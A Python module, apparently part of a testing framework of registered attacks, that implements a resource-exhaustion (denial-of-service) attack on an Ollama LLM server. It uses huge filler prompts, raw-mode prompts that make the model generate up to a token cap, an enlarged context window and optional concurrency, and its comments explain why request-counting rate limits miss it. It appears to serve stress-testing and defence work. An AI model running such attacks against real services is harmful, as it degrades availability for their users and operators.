# Resource exhaustion: only a few requests, but each one is very expensive.
# The cost of an LLM request depends on tokens, not on the number of requests:
#   long_prompt: a huge text to read (cost is in reading the prompt)
#   long_output: a tiny prompt that asks for a very long answer (cost is in generating)
# Ollama's own API also lets the client pick num_ctx (how many tokens the model
# keeps in view), so the attacker can make the context bigger than the default.
# A rate limit that counts requests sees almost nothing here.
import os
import time
from concurrent.futures import ThreadPoolExecutor

import httpx

from attacks.base import Attack, register

MODEL = os.environ.get("MODEL", "qwen2.5:0.5b")
MODES = os.environ.get("RESOURCE_MODE", "long_prompt,long_output")
REQUESTS = int(os.environ.get("RESOURCE_REQUESTS", "3"))         # per mode
MAX_TOKENS = int(os.environ.get("RESOURCE_MAX_TOKENS", "2000"))  # output limit
PROMPT_WORDS = int(os.environ.get("RESOURCE_PROMPT_WORDS", "5000"))
NUM_CTX = int(os.environ.get("RESOURCE_NUM_CTX", "8192"))
# how many requests are sent at once. 1 = one after another, like in all earlier runs
CONCURRENCY = int(os.environ.get("RESOURCE_CONCURRENCY", "1"))

WORDS = [
    "network", "server", "packet", "model", "token", "memory", "cache", "request", "latency",
    "firewall", "router", "switch", "cable", "signal", "protocol", "socket", "stream",
]


@register
class Resource(Attack):
    name = "resource"
    description = f"few expensive requests ({MODES}), {REQUESTS} each, max {MAX_TOKENS} tokens out, {CONCURRENCY} at once"

    def run(self):
        modes = [m.strip() for m in MODES.split(",") if m.strip()]
        # the prompts are made here, in order, so a SEED gives the same ones however
        # many are sent at once
        jobs = [(mode, i + 1, self.make_prompt(mode)) for mode in modes for i in range(REQUESTS)]
        with httpx.Client(base_url=self.base_url, timeout=None) as client, \
                ThreadPoolExecutor(max_workers=CONCURRENCY) as pool:
            for job in jobs:
                pool.submit(self.send, client, *job)

    def make_prompt(self, mode):
        if mode == "long_prompt":
            filler = " ".join(self.rng.choice(WORDS) for _ in range(PROMPT_WORDS))
            return "Summarize this text in detail:\n\n" + filler
        if mode == "long_output":
            # asking "count to 10000" only works about half the time: the small model
            # often answers "Sure! 1 2 3 ... 10000" and stops. With raw=True (see send)
            # there's no chat template, so the model just continues the list it sees.
            return "".join(f"{i}\n" for i in range(1, 21))
        raise ValueError(f"unknown mode {mode!r} (use long_prompt or long_output)")

    def send(self, client, mode, n, prompt):
        if self.stop.is_set():
            return
        body = {
            "model": MODEL,
            "prompt": prompt,
            "stream": False,
            "raw": mode == "long_output",
            "options": {"num_predict": MAX_TOKENS, "num_ctx": NUM_CTX},
        }
        start = time.time()
        try:
            r = client.post("/api/generate", json=body)
            extra = {}
            if r.status_code == 200:
                j = r.json()
                extra = {"prompt_eval_count": j.get("prompt_eval_count"),
                         "eval_count": j.get("eval_count"),
                         "done_reason": j.get("done_reason")}
            self.log.event("/api/generate", start, r.status_code, mode=mode, n=n,
                           prompt_bytes=len(prompt.encode()), **extra)
        except Exception as e:
            self.log.event("/api/generate", start, "error", mode=mode, n=n,
                           prompt_bytes=len(prompt.encode()), error=type(e).__name__)
